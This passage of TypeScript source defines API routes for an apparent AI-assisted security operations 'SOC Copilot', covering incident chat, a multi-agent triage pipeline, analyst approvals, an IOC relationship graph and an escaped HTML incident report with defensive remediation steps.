  if (question.includes("indicator") || question.includes("ioc") || question.includes("ip address") || question.includes("domain")) {
    return [
      `## Indicators for ${incident.id}`,
      maliciousIocs.length > 0
        ? maliciousIocs.map((ioc) => `- ${ioc.type}: ${ioc.value}${ioc.findings ? ` - ${ioc.findings}` : ""}`).join("\n")
        : "No malicious indicators are recorded for this incident.",
    ].join("\n");
  }

  if (question.includes("first") || question.includes("recommend") || question.includes("what should") || question.includes("contain")) {
    return [
      `## Recommended first response for ${incident.id}`,
      "1. Isolate the affected host or domain controller from the network while preserving evidence.",
      "2. Block the confirmed malicious IPs, domains, and URLs at network controls.",
      "3. Disable or rotate the exposed administrator credentials and review successful logons.",
      "4. Preserve the uploaded log and collect endpoint telemetry before remediation.",
    ].join("\n");
  }

  if (question.includes("critical") || question.includes("finding") || question.includes("attack vector")) {
    return [
      `## Critical finding for ${incident.id}`,
      `The incident is classified ${incident.triageDetails?.severity || "UNKNOWN"} with a risk score of ${incident.riskScore}/100.`,
      "The strongest evidence is the PowerShell execution and payload transfer, combined with administrator authentication failures.",
      `ATT&CK evidence: ${techniques}`,
      `Malicious indicators: ${indicators}`,
    ].join("\n");
  }

  return [
    `## Incident assessment: ${incident.title}`,
    `Analyst query: ${message}`,
    `Risk score: ${incident.riskScore}/100 | Severity: ${incident.triageDetails?.severity || "UNKNOWN"}`,
    "",
    `ATT&CK mappings: ${techniques}`,
    `Malicious indicators: ${indicators}`,
    `Recent events: ${latestEvents || "No timeline events recorded."}`,
    "",
    "Recommended next actions:",
    "1. Contain affected hosts and preserve the original log file for evidence.",
    "2. Block confirmed malicious IPs, domains, URLs, and hashes at the relevant control points.",
    "3. Review administrator authentication activity and rotate exposed credentials.",
    "4. Hunt for the mapped ATT&CK techniques across endpoint and identity telemetry.",
  ].join("\n");
}

// 7. Execute Multi-Agent Graph Step
apiRouter.post("/incidents/:id/step", authenticateToken, async (req: AuthenticatedRequest, res: Response) => {
  const incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident not found" });
  }

  try {
    const { socGraph } = await import("../agents/coordinator");
    const nextNode = req.body.nextNode;
    const updatedState = await socGraph.step(incident, nextNode);
    incidentsStore.set(incident.id, updatedState);
    res.json(updatedState);
  } catch (err: any) {
    logger.error("API_ROUTER", `Agent graph execution failure: ${err.message}`);
    res.status(500).json({ error: "Agent graph execution failed", message: err.message });
  }
});

// 7b. Auto-Execute Full Multi-Agent Pipeline (Runs all 8 stages sequentially)
apiRouter.post("/incidents/:id/auto-execute", authenticateToken, async (req: AuthenticatedRequest, res: Response) => {
  let incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident not found" });
  }

  try {
    const { socGraph } = await import("../agents/coordinator");
    const pipelineNodes = [
      "Supervisor",    // Routes to Triage
      "Triage",        // Severity assessment
      "Supervisor",    // Routes to IOC_Enrichment
      "IOC_Enrichment",// IOC extraction & threat intel
      "Supervisor",    // Routes to MITRE_Mapper
      "MITRE_Mapper",  // MITRE ATT&CK mapping
      "Supervisor",    // Routes to Investigation
      "Investigation_Agent", // Hypotheses & timeline
      "Supervisor",    // Routes to Attack_Story_Generator
      "Attack_Story_Generator", // Attack narrative
      "Supervisor",    // Routes to Threat_Prediction
      "Threat_Prediction", // Next actions prediction
      "Supervisor",    // Routes to Purple_Team
      "Purple_Team",   // Detection rules generation
      "Supervisor",    // Routes to Reporting
      "Reporting",     // Final report compilation
    ];

    for (const nodeName of pipelineNodes) {
      // Fetch fresh incident state each iteration
      const currentState = incidentsStore.get(incident.id);
      if (!currentState) throw new Error("Incident deleted during execution");
      if (currentState.status === "completed") break;

      const updatedState = await socGraph.step(currentState, nodeName);
      incidentsStore.set(incident.id, updatedState);
      incident = updatedState;

      // Small delay to allow state propagation
      await new Promise(resolve => setTimeout(resolve, 100));
    }

    logger.info("API_ROUTER", `Auto-execution pipeline completed for incident: ${incident.id}`);
    res.json(incident);
  } catch (err: any) {
    logger.error("API_ROUTER", `Auto-execution pipeline failure: ${err.message}`);
    res.status(500).json({ error: "Auto-execution pipeline failed", message: err.message });
  }
});

// 8. Submit Human Approval Decision
apiRouter.post("/incidents/:id/approve", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  const incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident not found" });
  }

  const { action, approved } = req.body;
  const analyst = req.user?.username;
  if (!action || typeof approved !== "boolean" || !analyst) {
    return res.status(400).json({ error: "Missing analyst approval parameters." });
  }

  incident.approvalsGranted = incident.approvalsGranted || {};
  incident.approvalsGranted[action] = {
    approved,
    analyst,
    timestamp: new Date().toISOString(),
  };

  incident.auditTrail.push({
    timestamp: new Date().toISOString(),
    agent: "Human Analyst",
    action: approved ? "APPROVE_ACTION" : "REJECT_ACTION",
    details: `Analyst '${analyst}' finalized review of [${action}] and marked as ${approved ? "APPROVED" : "REJECTED"}.`,
  });

  res.json(incident);
});

// 9. AI SOC RAG Chat Assistant
apiRouter.post("/incidents/:id/chat", authenticateToken, async (req: AuthenticatedRequest, res: Response) => {
  const incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident not found" });
  }

  const message = typeof req.body?.message === "string" ? req.body.message.trim() : "";
  if (!message || message.length > 4000) {
    return res.status(400).json({ error: "Message must be a non-empty string under 4000 characters." });
  }

  // Retrieve thread history
  const history = chatHistoryStore.get(incident.id) || [];
  history.push({ role: "user", content: message });

  try {
    // Inject log context into RAG prompt
    const contextPrompt = `You are an interactive Tier-3 AI SOC Analyst Copilot. Provide an elite, highly detailed, technical answer to the analyst's question based on the incident logs and state.
    
    Incident Context:
    ID: ${incident.id}
    Title: ${incident.title}
    Risk Score: ${incident.riskScore}/100
    Severity: ${incident.triageDetails?.severity || "HIGH"}y
    IOCs: ${JSON.stringify(incident.iocs)}
    MITRE ATT&CK Mappings: ${JSON.stringify(incident.mitreMappings)}
    Recent Timeline: ${JSON.stringify(incident.timeline)}
    Raw log excerpt: ${incident.rawLogs.slice(0, 1500)}

    Conversation History:
    ${history.slice(-6).map((h) => `${h.role.toUpperCase()}: ${h.content}`).join("\n")}
    
    Analyst's Query: "${message}"
    
    Formulate a clear, structured cybersecurity analysis response. Give highly concrete recommendations, threat assessment findings, and mitigation advice.`;

    const systemInstruction = "You are the primary interactive Tier-3 SOC Security Intelligence AI Chatbot. Respond with technical composure, deep insight, and crisp markdown layout.";

    const responseText = await queryAIEngine(contextPrompt, systemInstruction, false);
    
    const botReply = responseText && !responseText.startsWith("Local Sandbox Agent Fallback:")
      ? responseText
      : buildLocalChatResponse(incident, message);
    history.push({ role: "assistant", content: botReply });
    chatHistoryStore.set(incident.id, history);

    res.json({ history });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to process chat conversation", message: err.message });
  }
});

// Retrieve Chat History Thread
apiRouter.get("/incidents/:id/chat", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  const history = chatHistoryStore.get(req.params.id) || [];
  res.json(history);
});

// 10. IOC Relationship Graph Generator Route
apiRouter.get("/incidents/:id/relationship-graph", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  const incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident not found" });
  }

  // Create highly structured nodes and links for relationship mapping
  const nodes: any[] = [];
  const links: any[] = [];

  // Root Incident Node
  nodes.push({ id: "incident", label: incident.id, type: "incident", status: incident.status, details: incident.title });

  // Users Node
  const users = new Set<string>();
  const logs = logsStore.get(incident.id) || [];
  logs.forEach((log) => {
    if (log.username && log.username !== "system") {
      users.add(log.username);
    }
  });

  if (users.size === 0) users.add("administrator");

  Array.from(users).forEach((user) => {
    const userId = `user:${user}`;
    nodes.push({ id: userId, label: user, type: "user", details: "Target logon identity" });
    links.push({ source: "incident", target: userId, relation: "targets" });
  });

  // Host node
  nodes.push({ id: "host:DC-01", label: "DC-01", type: "host", details: "Core Active Directory Domain Controller" });
  links.push({ source: "incident", target: "host:DC-01", relation: "affects" });

  // IOC Nodes
  incident.iocs.forEach((ioc, index) => {
    const iocId = `ioc:${ioc.type}:${index}`;
    nodes.push({ id: iocId, label: ioc.value, type: ioc.type, reputation: ioc.reputation, details: ioc.findings });
    
    // Link to incident
    links.push({ source: "incident", target: iocId, relation: ioc.reputation === "malicious" ? "exhibits_threat" : "contains_ioc" });
  });

  res.json({ nodes, links });
});

// 11. Downloadable Incident & Threat Intel PDF-ready Report
apiRouter.get("/reports/:id/download", authenticateToken, (req: AuthenticatedRequest, res: Response) => {
  const incident = incidentsStore.get(req.params.id);
  if (!incident) {
    return res.status(404).json({ error: "Incident not found" });
  }

  // Return a stunning, professionally styled printable HTML report document that can be directly converted/printed.
  const htmlContent = `
  <!DOCTYPE html>
  <html>
  <head>
    <title>SOC COPILOT DETAILED REPORT: ${escapeHtml(incident.id)}</title>
    <style>
      body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background-color: #f3f4f6; color: #111827; margin: 0; padding: 40px; }
      .report-container { max-width: 900px; margin: 0 auto; background-color: #ffffff; padding: 50px; border-radius: 8px; box-shadow: 0 4px 6px rgba(0,0,0,0.05), 0 1px 3px rgba(0,0,0,0.1); border-top: 6px solid #10b981; }
      .header-title { font-size: 28px; font-weight: bold; margin-bottom: 5px; color: #111827; }
      .header-subtitle { font-size: 14px; text-transform: uppercase; letter-spacing: 0.1em; color: #6b7280; font-family: monospace; }
      .metadata-grid { display: grid; grid-template-cols: 1fr 1fr; gap: 20px; border-bottom: 2px solid #e5e7eb; padding-bottom: 25px; margin-bottom: 30px; margin-top: 25px; }
      .metadata-item { font-size: 13px; font-family: monospace; }
      .metadata-label { color: #6b7280; font-weight: bold; }
      .metadata-value { color: #111827; font-weight: bold; margin-top: 3px; }
      .section-title { font-size: 18px; font-weight: bold; border-bottom: 2px solid #e5e7eb; padding-bottom: 8px; margin-top: 40px; margin-bottom: 15px; color: #064e3b; text-transform: uppercase; letter-spacing: 0.05em; }
      p, li { line-height: 1.6; font-size: 14px; color: #374151; }
      table { width: 100%; border-collapse: collapse; margin-top: 15px; margin-bottom: 15px; }
      th, td { border: 1px solid #e5e7eb; padding: 12px; text-align: left; font-size: 13px; }
      th { background-color: #f9fafb; font-weight: bold; color: #374151; }
      .badge { display: inline-block; padding: 2px 8px; font-size: 10px; font-weight: bold; border-radius: 4px; font-family: monospace; }
      .badge-malicious { background-color: #fee2e2; color: #b91c1c; }
      .badge-suspicious { background-color: #fef3c7; color: #d97706; }
      .badge-clean { background-color: #d1fae5; color: #065f46; }
      .badge-critical { background-color: #ef4444; color: #ffffff; }
      .footer { margin-top: 60px; font-size: 11px; text-align: center; color: #9ca3af; font-family: monospace; border-top: 1px solid #e5e7eb; padding-top: 20px; }
    </style>
  </head>
  <body>
    <div class="report-container">
      <div class="header-subtitle">SOC COPILOT SECURE THREAT INTELLIGENCE AND INCIDENT REPORT</div>
      <div class="header-title">INCIDENT INVESTIGATION SUMMARY</div>
      
      <div class="metadata-grid">
        <div class="metadata-item">
          <div class="metadata-label">INCIDENT ID</div>
          <div class="metadata-value">${escapeHtml(incident.id)}</div>
        </div>
        <div class="metadata-item">
          <div class="metadata-label">CLASSIFICATION</div>
          <div class="metadata-value">SEC-STRICT | PROPRIETARY</div>
        </div>
        <div class="metadata-item">
          <div class="metadata-label">AGGREGATE RISK SCORE</div>
          <div class="metadata-value" style="color: #ef4444; font-size: 18px;">${escapeHtml(incident.riskScore)}/100</div>
        </div>
        <div class="metadata-item">
          <div class="metadata-label">SEVERITY LEVEL</div>
          <div class="metadata-value"><span class="badge badge-critical">${escapeHtml(incident.triageDetails?.severity || "HIGH")}</span></div>
        </div>
      </div>

      <div class="section-title">1. Executive Summary</div>
      <p>
        On <strong>${new Date().toISOString().slice(0, 10)}</strong>, the artificial intelligence multi-agent framework identified active cyber attacks targeting local production assets. The security alert title has been recorded as <strong>"${escapeHtml(incident.title)}"</strong>. The investigation indicates multiple malicious indicators (IOCs) carrying high reputation alert matches. This report outlines timeline indicators, threat context, and remediation guidelines.
      </p>

      <div class="section-title">2. Threat Intelligence Indicators (IOCs)</div>
      <table>
        <thead>
          <tr>
            <th>Type</th>
            <th>Value</th>
            <th>Source Feed</th>
            <th>Reputation</th>
            <th>Findings & Telemetry Matches</th>
          </tr>
        </thead>
        <tbody>
          ${incident.iocs.map((ioc) => `
            <tr>
              <td><strong>${escapeHtml(ioc.type)}</strong></td>
              <td><code>${escapeHtml(ioc.value)}</code></td>
              <td>${escapeHtml(ioc.source)}</td>
              <td><span class="badge badge-${escapeHtml(ioc.reputation ?? "unknown")}">${escapeHtml((ioc.reputation ?? "unknown").toUpperCase())}</span></td>
              <td>${escapeHtml(ioc.findings)}</td>
            </tr>
          `).join("")}
        </tbody>
      </table>

<div class="section-title">3. MITRE ATT&CK Matrix Mapping</div>
      <table>
        <thead>
          <tr>
            <th>MITRE Tactic</th>
            <th>Mapped Technique</th>
            <th>Associated Log Evidence</th>
            <th>Confidence</th>
          </tr>
        </thead>
        <tbody>
          ${(Array.isArray(incident.mitreMappings) ? incident.mitreMappings : []).map((m) => `
            <tr>
              <td><strong>${escapeHtml(m.tactic)}</strong></td>
              <td><code>${escapeHtml(m.technique)}</code></td>
              <td>${escapeHtml(m.evidence)}</td>
              <td>${escapeHtml(m.confidence)}%</td>
            </tr>
          `).join("")}
        </tbody>
      </table>

      <div class="section-title">4. chronological incident timeline</div>
      <table>
        <thead>
          <tr>
            <th>Timestamp</th>
            <th>Event Log Type</th>
            <th>Severity</th>
            <th>Process / Source</th>
            <th>Telemetry Details Excerpt</th>
          </tr>
        </thead>
        <tbody>
          ${incident.timeline.map((evt) => `
            <tr>
              <td><code>${escapeHtml(evt.timestamp)}</code></td>
              <td>${escapeHtml(evt.event)}</td>
              <td><strong>${escapeHtml(evt.severity)}</strong></td>
              <td><code>${escapeHtml(evt.source)}</code></td>
              <td>${escapeHtml(evt.details)}</td>
            </tr>
          `).join("")}
        </tbody>
      </table>

      <div class="section-title">5. Actions & Remediation</div>
      <ul>
        <li><strong>Network Control:</strong> Create border gateway block-rules to deny all incoming and outgoing connections from C2 servers.</li>
        <li><strong>Credential Roll:</strong> Require all users logging on or executing processes on DC-01 during this incident window to change passwords.</li>
        <li><strong>EDR Rule Deployment:</strong> Push custom Sigma and YARA rules compiled by the Purple Team to endpoint EDR agents immediately.</li>
      </ul>

      <div class="footer">
        Generated autonomously by SOC Copilot Multi-Agent Core Engine at ${new Date().toISOString()} | Lead Security Team Copy
      </div>
    </div>
  </body>
  </html>
  `;

  res.setHeader("Content-Type", "text/html");
  res.setHeader("Content-Disposition", `attachment; filename=soc_copilot_report_${incident.id}.html`);
  res.send(htmlContent);
});
